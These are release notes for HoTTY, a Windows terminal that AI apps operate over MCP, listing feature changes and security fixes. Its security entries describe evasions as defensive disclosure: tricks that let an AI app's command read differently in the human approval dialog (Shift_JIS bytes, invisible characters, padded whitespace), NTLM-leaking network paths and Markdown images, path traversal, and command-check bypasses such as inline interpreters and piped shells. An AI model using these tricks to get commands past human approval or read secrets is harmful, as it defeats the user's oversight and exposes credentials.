# Release Notes

## v2.2.6

**Cookies, bearer tokens and passwords in connection strings are now masked in more of the ways they are written, before an AI app reads them. If you use HoTTY with an AI app, please update.**

### Security

- **These stayed readable to an AI app over MCP, in full or in part, and are now masked:**
  - a cookie whose value is in quotes, sits in a JSON string, or is followed by a second cookie header
  - cookies written as `Cookies:`, `cookie=` or `Set-Cookie2:`, passed to curl with `-b`, or listed in a browser's HAR export
  - a bearer token in quotes, such as `Authorization: Bearer "…"`
  - `Pwd=` and `Password=` in a connection string, when the value is in quotes or in `{…}`, or comes first in the string

  If an AI app may have read one of these, change it. Masking works on known patterns, so it cannot promise to catch every secret.

## v2.2.5

**A host set to go through a jumpbox now really does. Until now HoTTY ignored that setting and connected directly. This release also closes a way out of the File Server's folder, and masks more secrets before an AI app reads them. Please update.**

**If you chose a jumpbox for a Telnet host in v2.0.0 to v2.2.4,** its login went over the direct path without encryption. Change that password if the path was not trusted.

### Improvements

- **A jumpbox that cannot be used stops the connection, and the reason is shown.** HoTTY never falls back to a direct one. One jumpbox per host is supported; a jumpbox that itself needs a jumpbox is refused.
- **A saved host keeps its jumpbox** when you save an open tab to the Host Tree.
- **A jumpbox that no longer exists is shown in the host's form,** so you can choose another.
- **The approval for an AI app's connection names the jumpbox.**

### Bug Fixes

- **The jumpbox chosen for an SSH or Telnet host was ignored.** The host was reached directly, although the Host Tree showed "via".
- **Pressing Enter while a saved login was still being decrypted could start the connection too early.**
- **A refused SSH connection shows "Connection refused"** instead of the long text from Windows. Other common network errors are short too.

### Security

- **A file sent to the File Server could land outside the shared folder.** A name with a drive letter in the middle, such as `a/D:C:name`, got past the check. It needed uploads to be allowed and a whole drive, or a folder that holds HoTTY's own, to be shared. Over TFTP no login was needed. Names with a `:` are now refused.
- **More secrets are masked before an AI app reads them over MCP:**
  - a secret in a long line that wraps, when the read starts in the middle of that line
  - Cisco `md5 7 …`, `secret level 15 5 …` and `server-key`, GLBP and NHRP authentication
  - Huawei `authentication-mode` and `privacy-mode`, FortiOS `auth-pwd` / `priv-pwd`, Wi-Fi passphrases
  - options such as `--token …`, `mysql -p…`, `snmpget -c …` and `redis-cli -a …`, and cookies
  - GitHub, GitLab, Slack, Google and npm tokens, JWTs and password hashes, even with no keyword beside them

  If an AI app may have read one of these, change it. Masking works on known patterns, so it cannot promise to catch every secret.
- **A command from an AI app can no longer push its end out of sight.** Special characters that look blank are refused, the full-width space included. A long run of normal spaces is shown as its length.
- **A double-click can no longer accept the next question unread.** When several host keys or VM starts wait for an answer, the accept button is off for a moment on each, and **Reject** or **Cancel** is selected first.

## v2.2.4

**HoTTY has a new logo: a purple H, in the same family as Yagra and Yagra Census. Icons and text now sit on one line across the app, and tabs can be closed with the mouse in the narrow dock.**

### New Features

- **The narrow dock has a close button.** Point at a tab and the × appears in its corner. Until now, tabs there had no × and needed a middle click.

### Improvements

- **New logo** on the app icon, the installer and the **About** tab.
- **Icons and text line up.** Labels sat about 1 px low beside their icons, in English and in Japanese, Chinese and Korean. Close and arrow signs are drawn the same way at every font size.
- **The state dot on tabs is gone.** The count of new lines and the target or error text stay as they were. In the narrow dock, new output colours the tab's icon. **There, a lost connection no longer has a mark of its own;** point at the tab to see an error, or use the wide dock.
- **Whois Search is ready to type.** The cursor is in the box as soon as the pane is active, unless the box already holds something.
- **Dates in Whois Search are written the same way.** `2027/02/28` from `.jp` now reads `2027-02-28`. Formats that do not start with the year stay as the registry wrote them.
- **The website moved to `hotty.yagra.dev`.** The old address forwards to it.

### Bug Fixes

- **Some menus and lists used a different font from the rest of the app.**

## v2.2.3

**Quoted secrets are masked in a new way before an AI app reads them. This closes cases that were still open, one of them new in v2.2.2, so please update.**

### Security

- **HoTTY no longer guesses where a quoted secret ends.** When a line can be read in two ways, everything that could be part of the secret is masked. Now and then this also hides a word right after a password.
- **A secret after a value that ends in a backslash could stay visible.** In `password="abc\" token="hunter2"`, v2.2.2 masked the first value but showed `hunter2` to the AI app. Earlier versions masked both.
- **Single-quoted passwords with spaces in device settings are masked whole.** In `set password 'ab cd'`, only the first word was masked. This was so in every earlier version.

If an AI app may have read such a line, change that password.

## v2.2.2

**A quoted password that contains a quote mark is masked to its end before an AI app reads it. v2.2.1 left the rest of it visible in some cases, so please update.**

### Bug Fixes

- **Values copied from Whois Search no longer carry line breaks or control characters** that came with the registry's reply. Pasted into a terminal, a line break could have run what followed it.

### Security

- **The end of a quoted secret could reach an AI app unmasked.** When the value held an escaped quote (`\"`), or had text attached after the closing quote, the part after that quote stayed visible. v2.2.1 introduced this for lines such as `password "ab\"cd"`; `DB_PASSWORD="ab\"cd"` and `"password": "ab\"cd"` were affected in earlier versions too. If an AI app may have read such a line, change that password.
- **`p521` is updated to 0.14.1 and `ecdsa` to 0.17.1** (RUSTSEC-2026-0662). HoTTY did not use the affected function.

## v2.2.1

**A new Whois Search pane shows who holds an IP address, a domain or an AS number, and where to report abuse. Many more kinds of secret are masked before an AI app reads them.**

**If an AI app was allowed to read your terminals or logs in an earlier version,** check whether they showed any of the secrets listed under **Security**, and change those that matter.

### New Features

- **Whois Search.** Open it from **New Session**. Enter an IP address, a domain or an AS number; a URL or a mail address works too. The pane shows the holder, the abuse contact, the dates and name servers of a domain, and the AS that announces an address.
- **It asks the registry in charge, only when you press Search.** Most lookups use RDAP over HTTPS. Domains such as `.jp`, `.io` and `.de` use classic WHOIS on TCP port 43, which is not encrypted. The announcing AS comes from RIPEstat. Private addresses and names such as `nas.local` are answered on your PC and never sent. **A host name under a public domain is sent as it is.** The pane can be turned off in **Settings → Features**.

### Bug Fixes

- **A COM port that another program is using is reported as in use.** HoTTY said the port was not found.

### Security

- **More secrets are masked before an AI app reads them over MCP.** These went through unmasked in earlier versions:
  - names with a prefix, such as `DB_PASSWORD=`, `GITHUB_TOKEN=`, `AWS_SECRET_ACCESS_KEY=` and `"dbPassword":`
  - Cisco `key 7 …` lines in TACACS+ and RADIUS server blocks, and `pre-shared-key` with an address, `local`, `remote` or `ascii-text`
  - `snmp-server user` passwords and the community in `snmp-server host`
  - `wpa-psk` keys and HSRP / VRRP authentication strings
  - passwords in `https://user:password@host`, `Authorization: Basic`, `curl -u` and `sshpass -p`

  Masking works on known patterns, so it cannot promise to catch every secret. Now and then it may hide a word that is not one.
- **Jump host credentials are wiped from memory when the login fails too,** not only when it succeeds.
- **The debug log no longer records the raw metadata of a GCP instance or project.**
- **`curve25519-dalek` is updated to 5.1.0** (RUSTSEC-2026-0620). HoTTY did not use the code with the bug.
- **`accounts.google.com` is off the list of sites HoTTY may open in your browser.** Only the removed AI Chat used it.

## v2.2.0

**AI apps such as Claude Desktop and LM Studio now drive HoTTY over MCP, and the built-in AI Chat is gone. The Web Browser pane, prompt markers and Markdown rendering are removed too. SNMP logins live on hosts in the host tree, and a Shift_JIS shell can no longer run a different command from the one shown.**

Rolls up v2.2.0-beta1 and beta2, plus the fixes below. HoTTY's job changes from "a terminal with AI inside" to "a terminal that AI apps can operate safely": the AI app does the thinking, and HoTTY runs the terminal and asks you before anything reaches a device.

**Before you update:** Web Browser bookmarks and saved AI keys are deleted on first start, and passwords and cookies the Web Browser pane saved can only be cleared from inside v2.1.x. See **Removed**.

**After you update:** set your SNMP community or v3 login again, on the host in the host tree.

### Removed

- **AI Chat and everything built on it.** The AI Chat pane and its own window, the five providers (Gemini, Vertex AI, Anthropic, OpenAI, local LLM), Ask AI on a selection, Interactive and Watch modes, AI-opened terminals, and the AI tab in Settings. **Saved API keys, AI settings and the data-sharing consent are deleted on first start.** Chat transcripts already in your log folder are left alone.
- **The Web Browser pane and its bookmarks.** Bookmarks are deleted on first start; there is no export. **Passwords and cookies the pane saved stay in HoTTY's WebView2 profile** — to remove them, open the Web Browser pane in v2.1.x and clear its browsing data *before* updating.
- **Prompt markers.** The coloured marks on a pane's right edge, click-to-select a command's output, and the prompt pattern settings in Settings → Appearance are gone. Select text by dragging as usual.
- **Markdown rendering.** The Log Viewer opens `.md` files as plain text, and Settings → Versions shows release notes as plain text.
- **Passwords in Interface Traffic's "Used before" list.** The list keeps the devices but no longer stores their logins; the ones saved there are deleted on first start.

### New Features

- **AI apps can open a shell on this PC.** Over MCP, `list_hosts` also lists the shells HoTTY found (PowerShell, Command Prompt, each WSL distribution, Git Bash), and `connect` opens one in a new tab after you approve it in HoTTY. The app cannot name a shell or path HoTTY did not find itself.
- **Ping Monitor over MCP.** `list_ping_monitors` shows each monitor's targets with loss and reply times, `start_ping_monitor` starts one after you approve it, and `stop_ping_monitor` stops one. A monitor keeps collecting results while its tab is hidden.
- **Interface Traffic over MCP.** `list_interface_traffic` shows each port's rates, utilisation, errors and discards; `start_interface_traffic` starts watching a host that has SNMP set up, after you approve it; `stop_interface_traffic` stops it. The app passes only the host; the community never leaves HoTTY, and `list_hosts` says only whether a host has SNMP.
- **SNMP settings on hosts.** A saved host's form in the connection dialog, and **Add Host** in the host tree, have an **SNMP** section: version, port and the community or v3 login. Interface Traffic can then watch that host by picking it from the host tree.
- **SNMP credential sets.** **Settings → Credentials** has two lists, **SSH / Telnet** and **SNMP**, each with its own **Add**. A host picks its login set and its SNMP set separately.
- **The command lists moved to Settings → MCP** as **Marked safe** and **Marked with a warning**. They only label a command in the approval dialog; every command still asks.

### Improvements

- **Command Prompt, PowerShell, Git Bash, WSL and GCP IAP tabs always use UTF-8.** The encoding setting now applies to SSH, Telnet and serial only. Windows' own terminal layer speaks UTF-8, so Japanese typed in these tabs is sent correctly even when Shift_JIS or EUC-JP is the default.
- **Host tree exports carry SNMP logins** the same way as other logins: included with **Include usernames and passwords**, encrypted with the export password, and left out when it is off.
- **MCP refusals say how to fix the call.** A wrong session, log or host id names the tool that lists valid ones, and a request you refused says not to retry it. This helps smaller local models.
- **The first MCP client choice reads "Claude Desktop / LM Studio / Cline (mcpServers)"** — the same snippet works for any app that uses the `mcpServers` settings format.
- **Failures are explained in words** when gcloud cannot start, a background image cannot be copied, or a firewall rule is not added, instead of showing the system's raw error.
- **Smaller app.** Dropping the AI providers and the browser removed several dependencies (`marked`, `dompurify`, `jsonwebtoken`, `webview2-com`).

### Bug Fixes

- **Text the session's encoding cannot carry is no longer sent as something else.** On a Shift_JIS or EUC-JP session, a character such as `é` went out as `&#233;`. HoTTY now sends nothing and says so. If a Telnet auto-login name or password has such a character, the login is skipped and the terminal shows why.
- **A change to the host tree or the credential sets in one window reaches the other windows.** The other windows kept the old tree, and saving there silently overwrote the change.

### Security

- **A Shift_JIS shell tab ran a different command from the one shown.** With Shift_JIS as the default encoding, the second byte of some Japanese characters reached Command Prompt, PowerShell or WSL as `|` or another shell symbol. A command an AI app asked for could read `echo ポcalc` in the approval dialog and run `calc`. These tabs now use UTF-8, where this cannot happen. **An SSH, Telnet or serial device must still use the encoding you picked for it.**
- **SNMP communities and v3 passwords are stored only DPAPI-encrypted on hosts and credential sets,** and the old per-device copies are deleted.
- **Text that comes from a device (interface descriptions, system name, SNMP errors) is masked like terminal output** before an AI app reads it.
- **Nothing renders Markdown any more,** so the path behind the login-hash (NTLM) leaks fixed in v2.1.6 is gone as a whole.
- **The AI providers' addresses are removed from the app's network allow-list (CSP),** and the permission to close a window from code, which only the AI window used, is no longer granted.
- **Development tools updated:** `vite` 8.1.7 (GHSA-p4f5-76q4-ffq7), `semver` 7.8.6 / 6.3.2 (GHSA-rfgr-cjwv-66j6) and `parse5` 8.1.1 (GHSA-wp8c-jm64-5g84). They are used only to build and test HoTTY and are not part of the installed app.
- **v2.1.x will not receive security fixes any more.** If you stay on v2.1.x for AI Chat, plan to move.

## v2.2.0-beta2

**SNMP logins now live on hosts in the host tree, and AI apps can start, read and stop the Ping Monitor and Interface Traffic over MCP.**

**After updating, set your SNMP community or v3 login again on the host in the host tree.** The Interface Traffic pane's **Used before** list keeps the devices but no longer stores their passwords, so the ones saved there are deleted on first start.

### New Features

- **SNMP settings on hosts.** A saved host's form in the connection dialog, and **Add Host** in the host tree, have an **SNMP** section: version, port and the community or v3 login. Interface Traffic can then watch that host by picking it from the host tree.
- **SNMP credential sets.** **Settings → Credentials** has two lists, **SSH / Telnet** and **SNMP**, each with its own **Add**. A host picks its login set and its SNMP set separately.
- **Ping Monitor over MCP.** `list_ping_monitors` shows each monitor's targets with loss and reply times, `start_ping_monitor` starts one after you approve it in HoTTY, and `stop_ping_monitor` stops one. A monitor keeps collecting results while its tab is hidden.
- **Interface Traffic over MCP.** `list_interface_traffic` shows each port's rates, utilisation, errors and discards; `start_interface_traffic` starts watching a host that has SNMP set up, after you approve it; `stop_interface_traffic` stops it. The app passes only the host; the community never leaves HoTTY, and `list_hosts` says only whether a host has SNMP.

### Improvements

- **Host tree exports carry SNMP logins** the same way as other logins: included with **Include usernames and passwords**, encrypted with the export password, and left out when it is off.
- **The credential set dialog title says which kind of set it is** (SSH / Telnet or SNMP), in every language.

### Bug Fixes

- **A change to the host tree or the credential sets in one window reaches the other windows.** The other windows kept the old tree, and saving there silently overwrote the change.

### Security

- **SNMP communities and v3 passwords are stored only DPAPI-encrypted on hosts and credential sets,** and the old per-device copies are deleted.
- **Text that comes from a device (interface descriptions, system name, SNMP errors) is masked like terminal output** before an AI app reads it.
- **The approval dialog for Interface Traffic shows the port that will be used** (161 when the host leaves it empty).
- **Development tools updated:** `vite` 8.1.7 (GHSA-p4f5-76q4-ffq7) and `semver` 7.8.6 / 6.3.2 (GHSA-rfgr-cjwv-66j6). Both are build-time only and not part of the installed app.

## v2.2.0-beta1

**The built-in AI Chat is gone: AI apps such as Claude Desktop and LM Studio drive HoTTY over MCP instead, and can now open a shell on this PC. The Web Browser pane, prompt markers and Markdown rendering are removed too.**

HoTTY's job changes from "a terminal with AI inside" to "a terminal that AI apps can operate safely". Thinking and searching belong to the AI app; HoTTY runs the terminal and asks you before anything reaches a device.

### Removed

- **AI Chat and everything built on it.** The AI Chat pane and its own window, the five providers (Gemini, Vertex AI, Anthropic, OpenAI, local LLM), Ask AI on a selection, Interactive and Watch modes, AI-opened terminals, and the AI tab in Settings. **Saved API keys, AI settings and the data-sharing consent are deleted on first start.** Chat transcripts already in your log folder are left alone.
- **The Web Browser pane and its bookmarks.** Bookmarks are deleted on first start; there is no export. **Passwords and cookies the pane saved stay in HoTTY's WebView2 profile** — to remove them, open the Web Browser pane in v2.1.x and clear its browsing data *before* updating.
- **Prompt markers.** The coloured marks on a pane's right edge, click-to-select a command's output, and the prompt pattern settings in Settings → Appearance are gone. Select text by dragging as usual.
- **Markdown rendering.** The Log Viewer opens `.md` files as plain text, and Settings → Versions shows release notes as plain text.

### New Features

- **AI apps can open a shell on this PC.** Over MCP, `list_hosts` now lists the shells HoTTY found (PowerShell, Command Prompt, each WSL distribution, Git Bash), and `connect` opens one in a new tab after you approve it in HoTTY. The app cannot name a shell or path HoTTY did not find itself.
- **The command lists moved to Settings → MCP** as **Marked safe** and **Marked with a warning**. They only label a command in the approval dialog; every command still asks.

### Improvements

- **The first MCP client choice reads "Claude Desktop / LM Studio / Cline (mcpServers)"** — the same snippet works for any app that uses the `mcpServers` settings format.
- **MCP refusals say how to fix the call.** A wrong session, log or host id names the tool that lists valid ones (`list_sessions`, `list_logs`, `list_hosts`), and a request you refused says not to retry it. This helps smaller local models.
- **Smaller app.** Dropping the AI providers and the browser removed several dependencies (`marked`, `dompurify`, `jsonwebtoken`, `webview2-com`).

### Security

- **Nothing renders Markdown any more,** so the path behind the three login-hash (NTLM) leaks fixed in v2.1.6-beta2 to beta4 is gone as a whole.
- **The AI providers' addresses are removed from the app's network allow-list (CSP),** and the permission to close a window from code, which only the AI window used, is no longer granted.
- **v2.1.x will not receive security fixes after v2.2 ships.** If you stay on v2.1.x for AI Chat, plan to move.

## v2.1.8

**Bug fixes: a mistyped import password can be retyped, AI Chat connects to hosts that use a credential set, Telnet auto-login sends non-ASCII logins correctly, and session logs no longer pick up stray characters.**

### Bug Fixes

- **A wrong password when importing a host tree can be retyped.** You used to have to pick the file again after one mistake.
- **AI Chat can connect to a host that uses a credential set.** It used to treat such a host as having no saved login. The connection card shows the set's username without opening its passwords.
- **MCP commands that end in `#` or `>`, and long commands that wrap, return their output.** The command's own echo was taken for the returning prompt, so the reply came back empty (`show run | include #`).
- **Telnet auto-login sends the username and password in the session's character set.** A login with non-ASCII characters used to fail when sent automatically but work when typed. A Telnet option message that carries the byte 0xFF no longer leaves stray characters on the screen.
- **Session logs no longer contain stray characters from color codes.** A `B` was left after many color resets (from `htop`, `less` and other full-screen programs), including when the code was split between two pieces of output. Inline images and terminal-multiplexer control strings are left out of the log too.
- **The import message counts hosts, not fields,** and says that the file came from an older version that cannot carry logins.
- **The File Server's SFTP no longer lets a client remove or rename the shared folder itself** (`rmdir /`), which broke every later upload until the folder was created again.

### Security

- **Importing a host tree drops every login stored in this PC's encrypted form, even one this PC could read.** A crafted file could otherwise attach your own saved passwords to a host that points at another server. Exports from v2.1.7 or later carry logins in a form this does not affect; older exports arrive without logins, as before.
- **The log folder approval dialog shows the folder that will actually be approved.** A folder path containing `..` could display one folder while approving its parent or the drive root.

## v2.1.7

**A host tree exported on one PC now imports on another with its usernames and passwords intact.**

### Improvements

- **Choose whether an export carries logins.** The export dialog has **Include usernames and passwords**, on by default. With it on, the file can be moved to another PC and the logins work there; the export password is then the only thing protecting them, so it must be at least 8 characters. Turn it off to share a host list: usernames, passwords and credential sets are left out.

### Bug Fixes

- **Importing a host tree on another PC no longer shows scrambled text in the username and password fields.** Logins used to be written in a form only the exporting PC could read. Export the tree again with this version to move the logins. A file written by an older version still imports, but its logins come in blank and the import says how many to re-enter.
- **Host tree export and import report what happened.** A failed export, a wrong import password and the result of **Sort by IP Range** used to show nothing; they now appear above the host tree.

## v2.1.6

**AI apps such as Claude Desktop can read and, with your approval, operate HoTTY's terminals over MCP, and hosts can share one saved login through credential sets. Rendered Markdown and pane backgrounds no longer make Windows send your login hash, and automatic command execution closes more ways around its checks.**

Rolls up v2.1.6-beta1 to beta4, plus the fixes below. **After updating, pick your pane background image again** in **Settings → Appearance**.

### New Features

- **Control from AI apps (MCP).** Turn on **Settings → MCP → Allow control from AI apps**, pick your app (Claude Desktop, Claude Code, VS Code, Cursor, Gemini CLI or Codex) and press **Copy setting** to get the snippet for its MCP settings. The app can then list your tabs, read their screens, new output and logs, and look up saved hosts. Off by default.
  - **Every action that reaches a device asks first.** A command, a key (except Ctrl+C), a connect and a close each show an approval dialog in HoTTY, titled with the app's name and with the app's one-line reason under **Why, according to \<app\>:**. Nothing runs if you refuse, or if nobody answers within two minutes.
  - **A command returns its output once the prompt is back,** so slow devices and long output are not cut short. If no prompt appears within 5 seconds, the reply says so and the app reads the rest later.
  - **Passwords and keys are never available to the app.** A connect uses the host's saved login without showing it, and output read by the app has secrets masked, as for AI Chat.
  - **A plug icon in the dock** shows while an app is connected. The connection is a local named pipe that only your own Windows account can open.
- **Credential sets.** Keep a username, password and enable password once in **Settings → Credentials**, then pick the set in a host's **Credentials** field instead of typing them for every host. Change the set and every host that uses it logs in with the new values. `Ctrl+Shift+E` sends the set's enable password. Deleting a set warns how many hosts use it.
- **Exported host trees carry their sets.** An `.htree` export includes the credential sets its hosts use, encrypted with the export password. A tree that uses no set is still written in the old format, so older HoTTY builds can read it.

### Improvements

- **The background image setting shows a preview of the picked image** instead of a URL field.
- **The GCP instance list works from the keyboard:** Enter connects to the selected VM, Space selects it.
- **Logs that are not UTF-8 open in the Log Viewer.** A file with Shift-JIS text or raw serial bytes used to be refused whole; the odd bytes now show as `�` and the rest reads.
- **AI providers that send `data:{…}` without a space** (some OpenAI-compatible local servers) are read correctly.

### Bug Fixes

- **Serial connections with flow control connect.** Choosing XON/XOFF or RTS/CTS always failed. Mark and Space parity and 1.5 stop bits, which the serial library cannot set, are no longer offered.
- **Passwords no longer land on the wrong host or device.** Switching quickly between hosts in the New Session dialog, or between saved devices in Interface Traffic, could fill in the previous one's username and password or SNMP community. A credential set edit that was closed while loading no longer reopens with its password filled in, and the next set's form stays locked until its own values are in.
- **Two host-key or VM-start prompts at once both stay on screen.** The second one used to replace the first, which then timed out.
- **Ctrl+C stops programs in local tabs again** when HoTTY was started from a launcher that ignores Ctrl+C.
- **Turning MCP off and on quickly** no longer leaves it unable to accept apps. **An approval whose app has hung up or timed out** leaves the screen instead of still sending the command when allowed.
- **Telnet window sizes with a 255** (such as 255 columns) no longer corrupt the size message sent to the device.
- **Interface Traffic shows every interface on devices with more than about 250 of them.**
- **Ping Monitor:** a router's "Destination host unreachable" is no longer counted as a reply, IPv6 replies are counted, and restarting with no valid target stops the old monitor.
- **AI Chat:** emptying the auto-run limit field no longer switches to unlimited, and the field can be cleared and retyped; Enter on a tab's close button closes it; right-clicking the Ask AI box no longer pastes into the terminal.
- **Paste confirmation:** Enter on a focused **Cancel** no longer pastes.
- **SSH keys:** the public key stays on screen after a key is generated, and a comment's length is counted in bytes, as the key file does, so a long non-ASCII comment is refused before you press Generate.
- **Host Tree:** a folder or host cannot be saved without a name (and a host without an address). A bookmark folder closes on the first click.

### Security

- **Rendered Markdown no longer loads images, media or a table's background image.** An image link in an AI reply or in a `.md` transcript opened in the Log Viewer could make HoTTY open a network path as soon as it was shown, and Windows then sent a hash of your login to that host. Images you attach to AI Chat still show.
- **HoTTY no longer serves files from anywhere on disk to its own window.** Pane backgrounds were loaded through Tauri's asset protocol, where a request for an image on a network path sent the same hash before it was checked. The picked image is now copied into HoTTY's data folder and served only from there, and only to HoTTY's windows.
- **More commands ask before automatic execution:**
  - a network path hidden after a comma (`Get-Content x,\\host\s`), or between curly quotes in PowerShell;
  - a parameter written with an en or em dash, which PowerShell reads as `-` (`Get-Process –cn host`);
  - `tasklist /s`, `systeminfo /s`, `Get-Process` / `Get-Service -ComputerName` and `Get-NetAdapter` / `Get-NetIPAddress` / `Get-NetRoute -CimSession`, which log in to another computer as you;
  - a `$VAR` between curly quotes on bash or sh, where they are not quotes and the variable expands.
- **Partial private keys are masked.** A key cut off at the edge of what AI Chat or an AI app reads, with only its BEGIN or END line, used to go out in the clear.
- **Commands from AI apps may not contain invisible formatting characters**, so the approval dialog cannot show text that reads differently from what is sent.
- **The approval dialog cannot be double-clicked through,** and **an imported host can only use a credential set from the same file**, so a crafted `.htree` cannot point a host at your saved login.
- **Dependency updates:** serde_json 1.0.157 (fixes RUSTSEC-2026-0649 and RUSTSEC-2026-0650; a crafted reply could crash HoTTY. Taken one day after its release because the crash reaches HoTTY through AI replies), russh 0.65.0, dompurify 3.5.0, i18next 26.3.4, url 2.5.9, cookie 0.18.3, cross-spawn 7.1.1 and minimatch 11.0.8 (build tools only).
- **Accepted, not exploitable in HoTTY:** RUSTSEC-2026-0620 (curve25519-dalek 5.0.0) affects only its AVX-512 backend, which HoTTY's build does not select.

## v2.1.6-beta4

**Pane background images no longer go through Tauri's file protocol, which could still make Windows send your login hash; pick your background image again after updating.**

### Improvements

- **The background image setting shows a preview of the picked image** instead of a URL field.

### Security

- **HoTTY no longer serves files from anywhere on disk to its own window.** A pane background used to be loaded through Tauri's asset protocol, which allowed every image file on the PC. A request for an image on a network path made Windows send a hash of your login to that host before the request was even checked, so narrowing the allowed paths could not fix it. The picked image is now copied into HoTTY's own data folder and served only from there, and only to HoTTY's windows (not to pages in the Web Browser pane).
  - **After updating, pick your background image again** in **Settings → Appearance**. The old setting is cleared because it pointed at the removed protocol.

## v2.1.6-beta3

**Closes the rest of the Markdown login leak: a table's background image in an AI reply or a `.md` file could still make Windows send your login hash.**

### Security

- **Rendered Markdown no longer loads a table's background image.** beta2 stopped images and other media, but a table or cell with a `background` attribute still opened a network path as soon as it was shown, and Windows then sent a hash of your login to that host. The attribute is now removed, along with others that load a source (`poster`, `srcset`, `ping`).

## v2.1.6-beta2

**Markdown in AI Chat and the Log Viewer no longer loads images, which could leak your Windows login; AI apps get a command's output back once the prompt returns, and approval dialogs show the app's reason.**

### Improvements

- **A command sent by an AI app returns its output once the prompt is back.** HoTTY waits until the device stops printing and a prompt is on the last line, so slow devices and long output are not cut short. If no prompt appears within 5 seconds, the reply says so and the app reads the rest later.
- **Approval dialogs show why the app is asking.** An app can give a one-line reason with a command, key, connect or close. It appears under **Why, according to \<app\>:**, apart from the command. It is the app's own claim and is not checked.

### Bug Fixes

- **Ctrl+C stops programs in local tabs again.** When HoTTY was started from a launcher that ignores Ctrl+C, every PowerShell, cmd or WSL tab inherited that, and `ping -t` could not be stopped, from the keyboard or from an AI app.

### Security

- **Rendered Markdown no longer loads images or other media.** An image link in an AI reply or in a `.md` transcript opened in the Log Viewer could make HoTTY open a network path as soon as it was shown. Windows then sends a hash of your login to that host. Text from a device, read by the AI, could cause such a link. Images you attach to AI Chat still show.
- **Commands from AI apps may not contain invisible formatting characters** (zero-width spaces, right-to-left overrides), so the approval dialog cannot show text that reads differently from what is sent. The same characters are removed from the app's reason.
- **Dependency updates:** dompurify 3.5.0, cross-spawn 7.1.1 (build tools only; clears the accepted GHSA-ghv9-86vm-4v8m). RUSTSEC-2026-0620 (curve25519-dalek) stays accepted as in beta1.

## v2.1.6-beta1

**AI apps such as Claude Desktop can now read and, with your approval, operate HoTTY's terminals over MCP, and hosts can share one saved login through credential sets.**

### New Features

- **Control from AI apps (MCP).** Turn on **Settings → MCP → Allow control from AI apps**, pick your app (Claude Desktop, Claude Code, VS Code, Cursor, Gemini CLI or Codex) and press **Copy setting** to get the snippet for its MCP settings. The app can then list your tabs, read their screens, new output and logs, and look up saved hosts. Off by default.
  - **Every action that reaches a device asks first.** A command, a key (except Ctrl+C), a connect and a close each show an approval dialog in HoTTY, titled with the app's name. Nothing runs if you refuse, or if nobody answers within two minutes.
  - **Passwords and keys are never available to the app.** A connect uses the host's saved login without showing it, and output read by the app has secrets masked, as for AI Chat.
  - **A plug icon in the dock** shows while an app is connected.
  - The connection is a local named pipe that only your own Windows account can open.
- **Credential sets.** Keep a username, password and enable password once in **Settings → Credentials**, then pick the set in a host's **Credentials** field instead of typing them for every host. Change the set and every host that uses it logs in with the new values. `Ctrl+Shift+E` sends the set's enable password. Deleting a set warns how many hosts use it.
- **Exported host trees carry their sets.** An `.htree` export includes the credential sets its hosts use, encrypted with the export password. A tree that uses no set is still written in the old format, so older HoTTY builds can read it.

### Security

- **The approval dialog cannot be double-clicked through.** When two requests arrive together, the second appears only after the first is answered, and its Allow button stays disabled for a moment, so the second click of a double-click never approves a request you have not read. Refuse is never delayed.
- **An imported host can only use a set from the same file.** Imported credential sets always get new IDs, and a host that names a set not in the file loses that link. A crafted `.htree` therefore cannot point a host at your own saved login. Re-importing your own export adds copies of its sets.
- **Dependency updates:** i18next 26.3.4, url 2.5.9, cookie 0.18.3, minimatch 11.0.8 (build tools only), russh 0.65.0 (clears the accepted RUSTSEC-2026-0495).
- **Accepted, not exploitable in HoTTY:** RUSTSEC-2026-0620 (curve25519-dalek 5.0.0) affects only its AVX-512 backend, which HoTTY's build does not select. GHSA-ghv9-86vm-4v8m (cross-spawn 7.0.6) is in the build tools only and is not shipped. Both fixes are newer than the update waiting period and will be taken between releases.

## v2.1.5

**A host can keep its enable password, and HoTTY types it into that host's terminal when you press Ctrl+Shift+E or the key button in the pane header.**

### New Features

- **Saved enable password.** A host in the Host Tree has a new **Enable Password** field for the device's privileged-mode password (Cisco `enable`, Huawei `super`, and the like). Fill it in when adding a host, or in the New Session dialog after picking a saved SSH or Telnet host. It is stored encrypted with Windows DPAPI, like the login password.
- **Send it to the terminal.** In a terminal opened from that host, press **`Ctrl+Shift+E`**, or click the key button in the pane header, to type the saved enable password followed by Enter. The button appears only when the host has one saved. The password is decrypted at that moment, goes only to that terminal, and is never sent when connecting. Holding the keys down sends it once.

### Security

- **Logs hide the enable password** the same way they hide the login password.
- **Accepted, not exploitable in HoTTY:** RUSTSEC-2026-0495 (russh 0.64.1) affects russh's SSH agent *server*; HoTTY is an SSH client and never runs it. GHSA-fc5q-39xc-vjpf (picomatch 4.0.7, no fixed release yet) is in the build and test tools only and is not shipped. Both are recorded with a reason and will be cleared by a dependency update between releases.

## v2.1.4

**Automatic command execution closes many more ways for a command to slip past its safety checks — saved Wi-Fi keys, inline code, network shares, cmd variables, git options — and HoTTY drops duplicate crypto libraries and HTTP/2.**

### Improvements

- **Fewer libraries in the build.** The encryption and Windows libraries now use the versions the SSH and app framework libraries already bring, so the older duplicates are gone. The HTTP client no longer includes HTTP/2; connections to AI providers, NetBox and the update check use HTTP/1.1. The Windows build compiles 492 crates instead of 510.

### Bug Fixes

- **A damaged .htree file no longer crashes the import.** A file whose encryption data has the wrong length is reported as an error.

### Security

- **Saved Wi-Fi keys are never shown to the AI on their own.** `netsh wlan show profile … key=clear` and `netsh wlan show hostednetwork setting=security` print a saved key in plain text, and terminal output goes to the AI provider. They always ask, whichever safety-check strategy you pick — also without the tag (`… corp clear`), with quotes or `^` mixed in, or abbreviated (`KEY=CL`, `s=sec`). `git credential fill` and other `git credential` commands, which print a stored password, ask the same way.
- **netsh asks unless it only shows something.** A bare `netsh`, `netsh wlan` or `netsh -c show` opens netsh's own prompt, where the next line is typed out of sight of the checks; text piped into `netsh` is treated the same way. `-a` and `-f` (commands from a file) and `-r` (another machine) also ask on every strategy.
- **These always ask, whichever strategy you pick:**
  - an interpreter given code on the command line — `python -c`, `node -e`, `bash -c`, `cmd /c`, `pwsh -EncodedCommand`, a bare `powershell <code>`, `deno eval`, also with the code glued to the option (`python3 -c'…'`, `perl -e'…'`) — and a program piped into a shell (`… | sh`, also behind `env` or `timeout`);
  - a PowerShell script block `{ … }` outside quotes, which PowerShell can run behind two whitelisted commands (`echo 1 | Get-Content -Path {iwr …}`);
